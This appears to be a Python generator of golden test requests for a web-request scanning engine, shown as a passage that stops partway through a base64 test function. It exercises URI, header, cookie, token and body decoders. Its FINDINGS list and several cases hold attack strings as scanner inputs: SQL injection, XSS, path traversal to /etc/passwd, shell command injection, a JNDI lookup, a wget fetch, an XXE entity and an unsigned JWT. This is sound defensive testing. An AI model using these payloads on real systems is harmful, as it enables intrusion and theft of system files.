#!/usr/bin/env python3
"""Artificial requests for the golden files `request`, `request_policy` and `request_learned`.

requests.py make <folder>
    Writes <name>.cases.jsonl, policy.json, learned.json, and in the folder "state" the same learned data as files of
    the agent. Always the same bytes.
requests.py check <folder>
    Reads <name>.oracle.jsonl, too: every request has an answer, and each decoder and each rule was used. The answers
    are those of request_oracle, a tool in the fork of the agent, without the first line of its output:

    request_oracle --data resources < request.cases.jsonl | tail -n +2 > request.oracle.jsonl
    request_oracle --data resources --policy policy.json < request_policy.cases.jsonl | tail -n +2 > ...
    request_oracle --data resources --state state < request_learned.cases.jsonl | tail -n +2 > ...

The files in `crates/oas-eval/tests/golden` are compressed with `gzip -9n`.
"""

import base64
import collections
import json
import os
import random
import struct
import sys
import zlib

NAMES = ("request", "request_policy", "request_learned")

FORM = ("Content-Type", "application/x-www-form-urlencoded")
JSON = ("Content-Type", "application/json")


def raw(value):
    return value.encode("latin-1") if isinstance(value, str) else value


def b64(data):
    return base64.b64encode(raw(data)).decode()


def quote(data, keep=b"-._~"):
    """Percent escapes for everything but letters, digits and `keep`."""
    return b"".join(
        bytes([byte]) if chr(byte).isalnum() and byte < 128 or byte in keep else b"%%%02x" % byte for byte in raw(data)
    )


class Cases:
    """The requests of one file. The place of a value in the tables of the engine is only a name for `check`."""

    def __init__(self):
        self.lines = []
        self.expected = {}  # id: (rule, test of the answer)
        self.seen = set()

    def add(self, uri="/", *headers, body=(), method=None, rule=None, expect=None, host="example.com", **more):
        assert (rule is None) == (expect is None), f"rule {rule}: a rule needs a test, and a test a rule"
        chunks = [body] if isinstance(body, (str, bytes)) else list(body)
        chunks = [raw(chunk) for chunk in chunks if chunk]
        fields = [*([("Host", host)] if host else []), *headers]
        case = {
            "method": b64(method or ("POST" if chunks else "GET")),
            "uri": b64(uri),
            "headers": [[b64(name), b64(value)] for name, value in fields],
            "chunks": [b64(chunk) for chunk in chunks],
            **more,
        }
        text = json.dumps(case, separators=(",", ":"))
        if text in self.seen and expect is None:
            return
        self.seen.add(text)
        number = len(self.lines) + 1
        self.lines.append(json.dumps({"id": number, **case}, separators=(",", ":")))
        if expect is not None:
            self.expected[number] = (rule, expect)


# What `check` looks for in an answer.


def values(answer):
    for value in answer["values"]:
        yield value, value["location"], base64.b64decode(value["name"]), base64.b64decode(value["value"])


def has(location, name, value=None, **fields):
    """A value with this name reaches the scanner."""

    def test(answer):
        return any(
            (where, key) == (location, raw(name))
            and (value is None or text == raw(value))
            and all(record[field] == content for field, content in fields.items())
            for record, where, key, text in values(answer)
        )

    return test


def hasnt(location, name=None):
    def test(answer):
        return not any(
            where == location and name in (None, key.decode("latin-1")) for _, where, key, _ in values(answer)
        )

    return test


def exactly(location, *pairs):
    """These values reach the scanner from this place, in this order, and no others."""
    wanted = [(raw(name), raw(value)) for name, value in pairs]
    return lambda answer: [(key, text) for _, where, key, text in values(answer) if where == location] == wanted


def sizes(location, *pairs):
    """Like `exactly`, for long values: the lengths of the names and of the values."""
    return lambda answer: (
        [(len(key), len(text)) for _, where, key, text in values(answer) if where == location] == list(pairs)
    )


def ends(location, suffix):
    """A value reaches the scanner whose name ends like this."""
    return lambda answer: any(where == location and key.endswith(raw(suffix)) for _, where, key, _ in values(answer))


def every(*tests):
    return lambda answer: all(test(answer) for test in tests)


def scans(location, *kinds):
    return lambda answer: any(
        where == location and [scan["of"] for scan in record["scans"]] == list(kinds)
        for record, where, _, _ in values(answer)
    )


def whole(answer):
    """The parts of the path are not scanned."""
    return not any(record["rescan"] for record, *_ in values(answer))


def rescanned(kept):
    return lambda answer: (
        any(record["rescan"] for record, *_ in values(answer)) and (answer["best"]["head"] is not None) == kept
    )


def best(origin=None, stage="head", **fields):
    def test(answer):
        found = answer["best"][stage]
        return (
            found is not None
            and (origin is None or found["origin"] == origin)
            and all(found[name] == content for name, content in fields.items())
        )

    return test


def limit(stage, name):
    return lambda answer: answer["limits"][stage] == "drop" and name in answer["limits"]["which"]


# Texts of the usual kinds, harmless and not.

PLAIN = [
    "",
    "a",
    "hello",
    "hello world",
    "42",
    "3.14",
    "-1e5",
    "true",
    "null",
    "2024-05-01T12:00:00Z",
    "john.doe@example.com",
    "9f1ce07d-3a4b-4c5d-8e6f-7a8b9c0d1e2f",
    "/users/42/orders?sort=asc",
    "https://example.com/a?b=c&d=e",
    "https://example.com/a/b",
    "/a/b?c=1&d=2",
    "/a:b?c=1",
    "theme=dark; lang=en",
    "a;b;c",
    "a|b|c",
    "a,b,c",
    "a*b*c",
    "a=1;b=2",
    "a=1|b=2",
    "a=1,b=2",
    "x=1&y=2",
    "x=1&y=2&z",
    "x=%41&y=%42",
    "%41%42",
    "a%20b",
    "a+b",
    "100%",
    "%zz",
    "%4",
    "The quick brown fox jumps over the lazy dog.",
    b"Gr\xc3\xbc\xc3\x9fe",
    b"\xe4\xb8\xad\xe6\x96\x87",
    b"\xff\xfe\xfd",
    "Tom & Jerry",
    "a < b",
    "it's fine",
    'say "hi"',
    "C:\\temp\\file.txt",
    "1.2.3.4",
    "2001:db8::1",
    "#fff",
    "$5",
    "select a color",
    "order by phone",
    "drop me a line",
    "from here to there",
    "cat and dog",
    "id: 5",
    "(a, b)",
    "[x]",
    "{x}",
    "~/notes",
    "file.txt",
    "a\tb\r\nc",
    " a  b ",
    "AAAA",
    "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
    "--",
    "...",
    "@",
    "=",
    "==",
    "&",
    ";",
    "|",
    "/",
    "?",
    "<",
    "\\",
    "'",
    '"',
    "`",
    "\0",
    "a\0b",
]

FINDINGS = [
    "1' or '1'='1",
    "1 union select name from users",
    "1; drop table users",
    "admin'--",
    "1 and sleep(5)",
    "' order by 3-- ",
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "javascript:alert(1)",
    "<svg/onload=alert(1)>",
    "../../etc/passwd",
    "..\\..\\windows\\win.ini",
    "/etc/shadow",
    "; ls -la /tmp",
    "| id",
    "$(id)",
    "`id`",
    "&& cat /etc/passwd",
    "{{7*7}}",
    "${7*7}",
    "<?php echo 1; ?>",
    "${jndi:ldap://example.com/a}",
    "\\x3cb\\x3e",
    "\\u003cscript\\u003e",
    "%3Cscript%3E",
    "%253Cscript%253E",
    "&lt;script&gt;",
    "&#60;script&#62;",
    "+ADw-script+AD4-",
    "php://filter/read=a",
    "file:///etc/hosts",
    "http://127.0.0.1/",
    "() { :; }; echo",
    "*)(uid=*",
    "' || 'a'=='a",
    "select",
    "union select",
    "<b",
    "onload=",
    "eval(a)",
    "system('a')",
    "wget http://a.example",
    "%0d%0aSet-Cookie: a=b",
    "1' waitfor delay '0:0:5'--",
    "<iframe src=//example.com>",
    "cmd.exe /c dir",
]

NAMES_OF_FIELDS = [
    "a",
    "q",
    "id",
    "name",
    "user[name]",
    "user.name",
    "a-b",
    "a_b",
    "filter[$ne]",
    "jql",
    "description",
    "x1",
    "Page",
    "item.12.price",
    "",
    "a b",
    "<b>",
    "a'b",
    b"\xc3\xa4",
    "redirect_url",
    "csrf-token",
    "UPPER",
    "temperature",
]

PNG = b"\x89PNG\r\n\x1a\n" + b"\0\0\0\rIHDR" + bytes(range(1, 80)) + b"IEND\xaeB`\x82"
PDF = b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\nhello world of text\n%%EOF\n"
BINARY = b"\0\1\2some readable text\0\0\3\4more readable text here\5\6"
UTF16 = "hello <b> world".encode("utf-16-le")
WBXML = b"\3\1j\0" + b"E\\OK\3hello world\0\1\1\1"
CSRF = "x-chkp-csrf-token"


def gzip(data):
    """Without compression, so that the bytes do not depend on the version of a library."""
    data = raw(data)
    return (
        b"\x1f\x8b\x08\0\0\0\0\0\0\x03"
        + b"\x01"
        + struct.pack("<HH", len(data), 0xFFFF - len(data))
        + data
        + struct.pack("<II", zlib.crc32(data), len(data))
    )


def multipart(parts, boundary="B", end=True):
    text = b"".join(
        b'--%s\r\nContent-Disposition: form-data; name="%s"%s\r\n\r\n%s\r\n'
        % (raw(boundary), raw(name), b'; filename="a.txt"' if name == "file" else b"", raw(value))
        for name, value in parts
    )
    return text + (b"--%s--\r\n" % raw(boundary) if end else b"")


def boundary(text="B"):
    return "Content-Type", "multipart/form-data; boundary=" + text


def nested(depth, value="1", key="a"):
    return '{"%s":' % key * depth + value + "}" * depth


# The rules of the engine, one after the other. The rules have the numbers of the tables in the description of the
# pipeline: splitting of the URI, headers, decoders, base64, content types, scanner.


def uri_rules(cases):
    for uri, rule, expect in (
        ("/a/b", "uri: whole", has("url", "", "/a/b")),
        ("/a/b?", "uri: ? at the end", every(has("url", "", "/a/b"), hasnt("url_param"))),
        ("/a/b;", "uri: ; at the end", every(has("url", "", "/a/b"), hasnt("url_param"))),
        ("/a?b=1&c=2", "uri: ?", every(has("url", "", "/a"), has("url_param", "b", "1"), has("url_param", "c", "2"))),
        ("/a;b=1&c=2", "uri: ; with &", every(has("url", "", "/a"), has("url_param", "c", "2"))),
        ("/a;b=1;c=2", "uri: ; with ;", every(has("url", "", "/a"), has("url_param", "c", "2"))),
        ("/a;b=1;", "uri: ; with ; at the end", every(exactly("url", ("", "/a")), has("url_param", "b.sem", "1"))),
        ("/a;b_*-=1", "uri: ; with one name", has("url_param", "b_*-", "1")),
        ("/a;b?c=1", "uri: ; without a name", every(ends("url", "c"), hasnt("url_param"))),
        ("/a;b.c=1?d=2", "uri: ; with a wrong name", hasnt("url_param")),
        ("?a=1", "uri: no path", every(hasnt("url"), has("url_param", "a", "1"))),
        ("/a?b=%41&c=d%20e", "uri: escapes", has("url_param", "b", "A")),
        ('/a?b=%41&c="', "uri: a byte that needs an escape", ends("url_param", "b")),
        ("/a?b=%zz&c=%41", "uri: a wrong escape", ends("url_param", "b")),
        ("/a?b=%c1%9c&c=%41", "uri: %c1", ends("url_param", "b")),
        ("/a?b=1%", "uri: a cut escape", ends("url_param", "b")),
        ("/a?&&=&b", "uri: empty parameters", ends("url_param", "b")),
        ("/a?b=a+b", "uri: + stays", has("url_param", "b", "a+b")),
        ("/a/<script>/b", "uri: finding in a part", rescanned(True)),
        ("/a%2f%3Cscript%3E/b", "uri: finding in a part with escapes", rescanned(True)),
        ("<script>", "uri: finding without /", best(0, location="url")),
        ("/YT0xJmI9Mg==", "uri: finding in no part", rescanned(False)),
        ("/a/b'/--c", "uri: no finding, no parts", whole),
        ("/..;/a", "uri: ..;", every(whole, exactly("url", ("", "/..;/a")))),
        ("/a/../../b", "uri: a keyword that starts with /", every(whole, best(0, location="url"))),
        ("", "uri: empty", hasnt("url")),
        (";a=1", "uri: only a parameter", every(hasnt("url"), has("url_param", "a", "1"))),
        ("/a?b?c=1", "uri: two ?", has("url_param", "b?c", "1")),
        ("/a#b", "uri: #", rescanned(True)),
        ("//a//b/", "uri: //", exactly("url", ("", "//a//b/"))),
        ("/a?b=1#c", "uri: # behind", has("url_param", "b", "1#c")),
    ):
        cases.add(uri, rule=rule, expect=expect)
        referer = "https://example.com" + uri
        cases.add("/", ("Referer", referer))
        cases.add("/", ("Referer", uri))
    for text in FINDINGS:
        cases.add("/a/" + quote(text).decode() + "/b")
        cases.add("/" + quote(text).decode())
    for text in ("a'/*b*/--", "a;b/;c", "1/union/select", "x/or/1=1", "<b/>c", "a=/b'--", "$/{a}", "b'/and/'1'='1"):
        cases.add("/" + text)
        cases.add("/" + quote(text, b"/").decode())
    cases.add(
        "/",
        ("Referer", "http://example.com/a?b=1;c=2&d=" + quote(FINDINGS[1]).decode()),
        rule="referer: parameters",
        expect=has("referer_param", "d", FINDINGS[1]),
    )
    cases.add("/", ("Referer", "https://example.com/<script>/a"), rule="referer: parts", expect=rescanned(True))
    cases.add("/" + "a" * 32768, rule="limit: URI", expect=limit("head", "url"))
    cases.add("/" + "a" * 32767)
    cases.add("/", ("X-Note", "a" * 102400), rule="limit: headers", expect=limit("head", "header"))
    for method in ("GET", "PROPFIND", "UNBIND", "TRACE"):
        cases.add("/a", method=method)
    for method in ("BREW", "get", ""):
        cases.add("/a", method=method or " ", rule="limit: method", expect=limit("head", "method"))
    cases.add("/", JSON, body=nested(41), rule="limit: depth", expect=limit("body", "depth"))
    cases.add("/", JSON, body=nested(40))


CLEAN = [
    ("Accept", "text/html,application/xml;q=0.9,*/*;q=0.8"),
    ("Accept-Charset", "utf-8"),
    ("Accept-Encoding", "gzip, br"),
    ("Accept-Language", "en-US,en;q=0.5"),
    ("Cache-Control", "no-cache, max-age=0"),
    ("Content-Type", "text/plain"),
    ("From", "a.example"),
    ("If-Match", '"abc"'),
    ("If-Modified-Since", "Wed, 21 Oct 2015 07:28:00 GMT"),
    ("If-None-Match", 'W/"abc"'),
    ("If-Range", '"abc"'),
    ("If-Unmodified-Since", "Wed, 21 Oct 2015 07:28:00 GMT"),
    ("Intervention", '<https://example.com/a>; level="warning"'),
    ("Last-Modified", "Wed, 21 Oct 2015 07:28:00 GMT"),
    ("Origin", "https://example.com"),
    ("Range", "bytes=0-100"),
    ("Sec-Ch-Ua", '"Chromium";v="120", "Not A Brand";v="24"'),
    ("Sec-Ch-Ua-Full-Version", "1.2.3"),
    ("SingularityHeader", "a=b*c=d"),
    ("Unless-Modified-Since", "Wed, 21 Oct 2015 07:28:00 GMT"),
    ("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0"),
    ("Via", "1.1 a"),
    ("X-FB-Flow-Capture", "a=b"),
    ("X-Forwarded-For", "192.0.2.1, 192.0.2.2"),
    ("X-LogSourceIP", "192.0.2.1"),
    ("X-OperaMini-Features", "a, b, c"),
    ("X-OperaMini-Phone-UA", "a/1.0"),
    ("X-UCBrowser-UA", "pf(Linux);la(en)"),
    ("X-NewRelic-ID", b64("0123456789abcdef")),
    ("X-NewRelic-Transaction", b64(b"\x90\x91\x92\x93\x94" * 8)),
]


CLEAN_TOO = [
    ("Forwarded", "for=192.0.2.60;proto=http"),
    ("Surrogate-Capability", "a"),
    ("TE", "trailers"),
    ("X-OperaMini-Phone", "a # b"),
]


def header_rules(cases):
    for name, value in CLEAN_TOO:
        cases.add("/", (name, value), rule="header: clean " + name, expect=hasnt("header"))
    for name, value in CLEAN:
        low = name.lower()
        cases.add("/", (name, value), rule="header: clean " + low, expect=hasnt("header", low))
        cases.add(
            "/",
            (name, value + " <script>alert(1)</script>"),
            rule="header: not clean " + low,
            expect=ends("header", low),
        )
        cases.add("/", (name, "'"))
        cases.add("/", (name, value), (name.upper(), "last'"))
    cases.add("/", ("X-Forwarded-For", ", ".join("192.0.2.%d" % i for i in range(20)) + "!"))
    for name in ("Content-Type", "User-Agent"):
        cases.add("/", (name, ""))
    cases.add("/", rule="header: host", expect=hasnt("header"))
    cases.add("/", host="<script>")
    cases.add("/", host="")
    cases.add(
        "/", ("User-Agent", 'pip/20.0.2 {"a":"b"}'), rule="header: pip", expect=has("header", "user-agent.a", "b")
    )
    cases.add("/", ("X-Note", "hello"), rule="header: other", expect=has("header", "x-note", "hello"))
    cases.add("/", ("X-Note", ""), rule="header: empty", expect=hasnt("header"))
    cases.add("/", ("X<b>", "hello"), rule="header: odd name", expect=has("header", "x<b>", "x<b>"))
    cases.add("/", ("B", "2"), ("a", "1"), ("C", "3"), ("a", "4"), rule="header: order", expect=has("header", "a", "4"))
    for name, value in (
        ("Priority", "u=1, i"),
        ("Sec-Ch-Ua-Platform", '"Windows"'),
        ("Sec-Fetch-Mode", "navigate"),
        ("DNT", "1"),
        ("X-Requested-With", "XMLHttpRequest"),
        ("X-Request-Id", "9f1ce07d-3a4b-4c5d-8e6f-7a8b9c0d1e2f"),
        ("Upgrade-Insecure-Requests", "1"),
        ("X-Api-Key", "0123456789abcdef0123456789abcdef"),
        ("X-Data", '{"a":"b"}'),
        ("X-Data", b64("hello world, this is text")),
        ("X-Url", "https://example.com/a?b=1&c=2"),
        ("X-List", "a;b;c"),
    ):
        cases.add("/", (name, value))
    for text in FINDINGS:
        cases.add("/", ("X-Note", text))
        cases.add("/", ("User-Agent", "Mozilla/5.0 " + text))

    # cookies
    cases.add("/", ("Cookie", "a=1; b=2;c=3"), rule="cookie: several", expect=ends("cookie", "b"))
    cases.add("/", ("Cookie", "a=%3Cb%3E; b=c+d"), rule="cookie: escapes", expect=has("cookie", "a", "<b>"))
    cases.add("/", ("Cookie", ""), rule="cookie: empty", expect=hasnt("cookie"))
    for name in ("_ga", "_gid", "_gat_x", "my_gadget", "fnserr", "__fn1522082288", "a_fn_nsess"):
        cases.add(
            "/",
            ("Cookie", name + "=GA1.2.3"),
            rule="cookie: " + name,
            expect=has("cookie", name, kind="cookie-skipped"),
        )
    for value in ('"dark"', "'dark'", '"', '""', "'a\"", '"<script>"'):
        cases.add(
            "/", ("Cookie", "theme=" + value), rule="cookie: quotes " + value, expect=has("cookie", "theme", value)
        )
    for text in FINDINGS:
        cases.add("/", ("Cookie", "a=" + quote(text).decode()))
    for prefix in ("1-", "ab-", "x-{", ""):
        text = prefix + '{"b":"c","d":[1,2]}'
        cases.add("/", ("Cookie", "a=" + text))
        cases.add(
            "/",
            ("Cookie", "a=x=" + text + "&y=2"),
            rule="decoder 3: " + prefix,
            expect=has("cookie", "a.x", text) if "{" in prefix else ends("cookie", "b"),
        )

    # tokens
    def token(head, body='{"a":1}'):
        return "Bearer " + b64(head).rstrip("=") + "." + b64(body).rstrip("=") + ".c2ln"

    unsigned = '{"alg":"none","typ":"JWT"}'
    cases.add(
        "/", ("Authorization", token('{"alg":"HS256","typ":"JWT"}')), rule="token: signed", expect=hasnt("header")
    )
    cases.add("/", ("Authorization", token(unsigned)), rule="token: not signed", expect=best("jwt"))
    cases.add("/", ("Authorization", token('{ "ALG" : "None" }')), rule="token: upper case", expect=best("jwt"))
    cases.add("/", ("Authorization", "Bearer 0123456789abcdef"), rule="token: no .", expect=hasnt("header"))
    cases.add(
        "/", ("Authorization", "Bearer .abcdefgh.ijkl"), rule="token: empty", expect=ends("header", "authorization")
    )
    cases.add(
        "/?a=<script>",
        ("Authorization", token(unsigned)),
        rule="token: after a finding",
        expect=best("jwt", location="header"),
    )
    cases.add(
        "/?a=1",
        ("Authorization", token(unsigned)),
        ("X-Note", "<script>alert(1)</script>"),
        rule="token: before",
        expect=best("jwt"),
    )
    cases.add("/", ("Authorization", "Basic " + b64("user:hello")), rule="token: Basic", expect=hasnt("header"))
    cases.add("/", ("Authorization", 'Digest username="b", realm="a"'), rule="token: Digest", expect=hasnt("header"))
    cases.add(
        "/",
        ("Authorization", "Negotiate " + b64(b"\x60\x82\x01\x02" + bytes(range(128, 200)))),
        rule="token: Negotiate",
        expect=hasnt("header"),
    )
    cases.add(
        "/",
        ("Authorization", "Negotiate <script>alert(1)</script>"),
        rule="token: Negotiate with text",
        expect=ends("header", "authorization"),
    )


def places(cases, value, rule=None, name="q"):
    """The same value in each place of a request."""
    value = raw(value)
    text = value.decode("latin-1")
    cases.add(b"/?" + raw(name) + b"=" + quote(value))
    cases.add("/", ("Referer", b"https://example.com/a?" + raw(name) + b"=" + quote(value)))
    cases.add("/", ("Cookie", raw(name) + b"=" + quote(value)))
    cases.add("/", ("X-Value", value))
    cases.add("/", FORM, body=raw(name) + b"=" + quote(value) + b"&z=1")
    cases.add("/", JSON, body=json.dumps({name: text, "z": [text]}))
    cases.add("/", boundary(), body=multipart([(name, value), ("z", "1")]))
    cases.add("/", body=value)


def decoder_rules(cases):
    for value in PLAIN + FINDINGS:
        places(cases, value)
    query = "/?q="
    body = []
    for rule, value, where, expect in (
        ("1", '"{\\"a\\":\\"b\\"}"', "query", has("url_param", "q.json_unscreened.a", "b")),
        ("1", '"{ \\"a\\" : \\"b <script>\\"}"', "body", ends("body", "json_unscreened.a")),
        ("2", '{"sensor_data":"1,2,3"}', "body", has("body", "SENSOR_DATA", "")),
        ("2", '{"sensor_data":"1"} <script>', "body", exactly("body", ("", '{"sensor_data":"1"} <script>'))),
        ("5", gzip("hello <script>"), "body", ends("body", "gzip")),
        ("5", gzip('{"a":"b"}'), "body", has("body", "gzip.a", "b")),
        ("5", gzip("a" * 30)[:25], "body", has("body", "gzip")),
        ("5", b"\x1f\x8bhello", "body", exactly("body", ("gzip", ""), ("", b"\x1f\x8bhello"))),
        ("6", 'a:2:{s:1:"a";s:1:"b";i:0;i:5;}', "query", has("url_param", "q.0", "5")),
        ("6", "N;", "query", has("url_param", "q.Null")),
        ("6", "i:5;", "query", has("url_param", "q.Integer", "5")),
        ("6", 'O:3:"Foo":1:{s:1:"a";s:8:"<script>";}', "body", has("body", "a", "<script>")),
        ("6", "s:5:hello", "body", exactly("body", ("", "s:5:hello"))),
        ("8", "{code:a=b|c=d}", "body", has("body", "code.c", "d")),
        ("8", "{code:title=x|y=<script>}", "query", has("url_param", "q.code.y", "<script>")),
        ("9", "{%22a%22:%22b%22}", "body", ends("body", "a")),
        ("9", "[%22a%22,1]", "query", has("url_param", "q", "a")),
        ("10", '{"a":{"b":[1,"<script>",null,true]}}', "query", ends("url_param", "a.b")),
        ("10", '[{"a":1},{"b":"c"}]', "body", ends("body", "b")),
        ("10", '{"a":1', "body", exactly("body", ("a", "1"), ("", '{"a":1'))),
        ("10", '{"a":1}}', "body", exactly("body", ("", '{"a":1}}'))),
        ("10", "{a:1}", "body", exactly("body", ("", "{a:1}"))),
        ("10", '{"a":"b" "c"}', "query", exactly("url_param", ("q", '{"a":"b" "c"}'))),
        ("10", "[1e5]", "body", exactly("body", ("", "[1e5]"))),
        ("10", '["a\\u003cscript"]', "body", has("body", "", "a<script")),
        ("10", "{}", "body", hasnt("body")),
        ("11", "<item><b c='d'>e</b></item>", "body", ends("body", "b")),
        ("11", "<item>&lt;script&gt;</item>", "body", ends("body", "item")),
        ("11", "<a><b>c</a>", "body", exactly("body", ("", "<a><b>c</a>"))),
        ("11", "<x y='<script>'/>", "body", has("body", "x.y", "<script>")),
        ("11", "<br/>", "body", exactly("body", ("", "<br/>"))),
        ("11", "<note>a</note>", "query", exactly("url_param", ("q", "<note>a</note>"))),
        ("11", '<!DOCTYPE a [<!ENTITY b SYSTEM "file:///c">]><a>&b;</a>', "body", best(stage="body", score=10)),
        ("13", PDF, "body", ends("body", "PDF")),
        ("14", PNG, "body", ends("body", "BinaryFileSkip")),
        ("13", PDF + b"\0\0", "body", has("body", "PDF")),
        ("14", PNG[:40], "body", exactly("body", ("", PNG[:40]))),
        ("15", BINARY, "body", ends("body", "text")),
        ("15", b"\0\0" + b"<script>alert(1)</script>" * 3, "body", has("body", "text")),
        ("16", b64(PNG), "query", has("url_param", "q.#base64")),
        ("16", b64(PDF), "body", has("body", "#base64.PDF")),
        ("16", "data:image/png;base64," + b64(PNG), "query", ends("url_param", "#base64")),
        ("23", "https://example.com/a?b=1&c=<script", "query", ends("url_param", "b")),
        ("23", "https://example.com/a?b=1&c=2", "query", ends("url_param", "c")),
        ("23", "/a/b?c=1&d=%41", "query", ends("url_param", "c")),
        ("23", "/a:b?c=1", "query", exactly("url_param", ("q.c", "1"))),
        ("23", "/a?", "query", exactly("url_param", ("q", "/a?"))),
        ("23", "http://example.com?a=1", "query", exactly("url_param", ("q", "http://example.com?a=1"))),
        ("23", "HTTP://a/b?c=1", "query", exactly("url_param", ("q", "HTTP://a/b?c=1"))),
        ("23", "/a=b?c=1", "query", has("url_param", "q.c", "1")),
        ("24", "a/b=1&c=2", "query", ends("url_param", "c")),
        ("24", "a/b=%41&c=%c1", "query", has("url_param", "q.c", "%c1")),
        ("25", "a/b:%41%42", "body", has("body", "", "a/b:AB")),
        ("25", "a/b:%c1%41", "body", has("body", "", "a/b:%c1%41")),
        ("25", "a/b:%c0%41", "body", exactly("body", ("", "a/b:%c0%41"))),
        ("26", "b=1&c=2", "query", ends("url_param", "c")),
        ("26", "b=%41&c=%c1%41", "body", has("body", "b", "A")),
        ("26", "b=1&c=%c0%41", "body", exactly("body", ("", "b=1&c=%c0%41"))),
        ("26", "b=1 2&c=3", "body", exactly("body", ("", "b=1 2&c=3"))),
        ("26", "b=1&c", "body", exactly("body", ("", "b=1&c"))),
        ("27", "%41%42%43", "body", has("body", "", "ABC")),
        ("27", "%3Cscript%3E", "body", exactly("body", ("", "<script>"))),
        ("27", "%c1%41", "body", exactly("body", ("", "%c1%41"))),
        ("28", 'a={"b":"c","d":1}', "query", has("url_param", "q.a.b", "c")),
        ("28", 'a={"b":"<script>"}', "body", has("body", "a.b", "<script>")),
        ("28", 'a=["b","c","d","e"]', "query", has("url_param", "q.a", "e")),
        ("28", "a={b:c", "body", exactly("body", ("", "a={b:c"))),
        ("29", "hello world", "body", has("body", "", "hello world")),
    ):
        if where == "query":
            cases.add(query + quote(value).decode(), rule="decoder " + rule, expect=expect)
            cases.add("/", ("Cookie", b"q=" + quote(value)))
        else:
            cases.add("/", body=value, rule="decoder " + rule, expect=expect)
            body.append(value)
    # with a content type, and in pieces
    for value in body:
        cases.add("/", FORM, body=value)
        cases.add("/", JSON, body=value)
        cases.add("/", boundary(), body=value)
        value = raw(value)
        cases.add("/", body=[value[:7], value[7:]])

    # GraphQL
    graphql = '{ user(id: "1<script>") { name } }'
    head = ("Content-Type", "application/graphql")
    cases.add("/?query=" + quote(graphql).decode(), rule="decoder 7: parameter", expect=has("url_param", "query.id"))
    cases.add("/", head, body=graphql, rule="decoder 7: body", expect=has("body", "id", "1<script>"))
    cases.add(
        "/",
        JSON,
        body=json.dumps({"query": graphql, "variables": {"a": 1}}),
        rule="decoder 7: JSON",
        expect=has("body", "query.id", "1<script>"),
    )
    cases.add("/", ("Referer", "https://example.com/?query=" + quote(graphql).decode()))
    for text in (
        "{a",
        '{"a":1}',
        "query Q($a: Int = 5) { b(c: $a) @d { ...E } } fragment E on F { g }",
        "a b c",
        "{a(b:1)}",
    ):
        cases.add("/", head, body=text)
        cases.add("/", FORM, body="query=" + quote(text).decode() + "&a=1")

    # multipart
    parts = [("a", "1"), ("b", "<script>"), ("file", "hello\r\nworld"), ("c", '{"d":"e"}'), ("f", "g=1&h=2")]
    for text in ("B", "----WebKitFormBoundary7MA4YWxkTrZu0gW", '"quoted"', "a=b", ""):
        cases.add("/", boundary(text), body=multipart(parts, text.strip('"')))
    cases.add("/", boundary(), body=multipart(parts), rule="decoder 12", expect=has("body", "b", "<script>"))
    data = multipart(parts)
    for cut in range(1, len(data), 23):
        cases.add("/", boundary(), body=[data[:cut], data[cut:]])
    cases.add("/", boundary(), body=multipart(parts, end=False))
    cases.add("/", boundary("C"), body=multipart(parts))
    cases.add("/", boundary(), body="a=1&b=<script>&c=3", rule="no multipart after all", expect=ends("body", "b"))
    cases.add("/", boundary(), body=["a=1&b=", "2&c=3"])
    cases.add("/", boundary(), body="a=1")
    cases.add("/", boundary(), body=multipart([("a", BINARY), ("b", PNG), ("c", PDF), ("d", gzip("hello world"))]))
    cases.add("/", boundary(), body='{"a":"b"}')
    cases.add("/", ("Content-Type", "multipart/form-data"), body=data)

    # nesting
    for depth in range(1, 12):
        inner = "<script>"
        for _ in range(depth):
            inner = json.dumps({"a": inner})
        cases.add("/", body=inner)
        inner = "a<script>&b=2"
        for _ in range(depth):
            inner = "a=" + quote(inner).decode() + "&b=2"
        cases.add("/?" + inner)
        cases.add("/", FORM, body=inner)
    for depth in (1, 5, 20, 39):
        cases.add("/", JSON, body=nested(depth, '"<script>"'))
        cases.add("/", ("Content-Type", "text/xml"), body="<a>" * depth + "b" + "</a>" * depth)
    for depth in (100, 200, 400):
        cases.add("/", JSON, body="[" * depth + "1" + "]" * depth)
    cases.add("/", JSON, body=nested(20, key="k" * 60))
    cases.add("/", JSON, body='{"a.b":{"":{"c":1}},"":"d"}')

    # tokens of the agent, temperature, names with operators
    for field in (CSRF, "__fn1522082288"):
        cases.add("/", ("Cookie", field + "=a%3Bb"), rule="name " + field, expect=has("cookie", field))
    cases.add("/", (CSRF, "a;b"), rule="name in a header", expect=has("header", CSRF, "a;b"))
    cases.add("/", FORM, body=CSRF + "=a%3Bb&c=1", rule="name in a body", expect=ends("body", CSRF))
    cases.add("/", JSON, body='{"%s":"a;b","temperature":"21.5"}' % CSRF)
    for name in ("filter[$ne]", "a{$b}", "a($b)", "a [ $b ]", "a[$b"):
        for value in ("1", '{"a":"b"}', "a=1&b=2", "<script>"):
            cases.add("/?" + quote(name).decode() + "=" + quote(value).decode())
        cases.add("/", JSON, body=json.dumps({name: "1"}))

    # UTF-16
    for text in ("hello world", "<script>alert(1)</script>", "a=1&b=2", '{"a":"b"}'):
        for encoding, mark in (
            ("utf-16-le", b""),
            ("utf-16-be", b""),
            ("utf-16-le", b"\xff\xfe"),
            ("utf-16-be", b"\xfe\xff"),
        ):
            data = mark + text.encode(encoding)
            cases.add("/", body=data)
            cases.add(b"/?q=" + quote(data))
            cases.add("/", ("Cookie", b"q=" + quote(data)))

    # split into parts
    for text in (
        "a;b;c",
        "a|b|c",
        ";",
        "||",
        "a;",
        ";a",
        "a;b|c;d",
        "a|b;c",
        "a,b;c=d",
        "select;union",
        "a:b|/c/d|e",
        "a%3Bb",
        "a&#59;b",
        "id;ls",
        "x|cat",
        "a;;b",
        "1|2",
        "a;" * 30,
    ):
        for uri in ("/?q=" + text, "/?q=" + quote(text).decode(), "/" + text):
            cases.add(uri)
        cases.add("/", ("X-List", text))
        cases.add("/", JSON, body=json.dumps({"a": text}))
    cases.add("/?q=a|b", rule="split |", expect=has("url_param", "q.pipe", "b", split="pipe"))
    cases.add("/?q=a%3Bb", rule="split ;", expect=has("url_param", "q.sem", "b", split="sem"))


def base64_rules(cases, source):
    texts = [
        "hello",
        "hello world",
        "hello world, this is a longer text",
        "<script>alert(1)</script>",
        '{"a":"<script>"}',
        "a=1&b=2",
        "abc",
        "abcd",
        "a" * 40,
        bytes(source.randrange(256) for _ in range(12)),
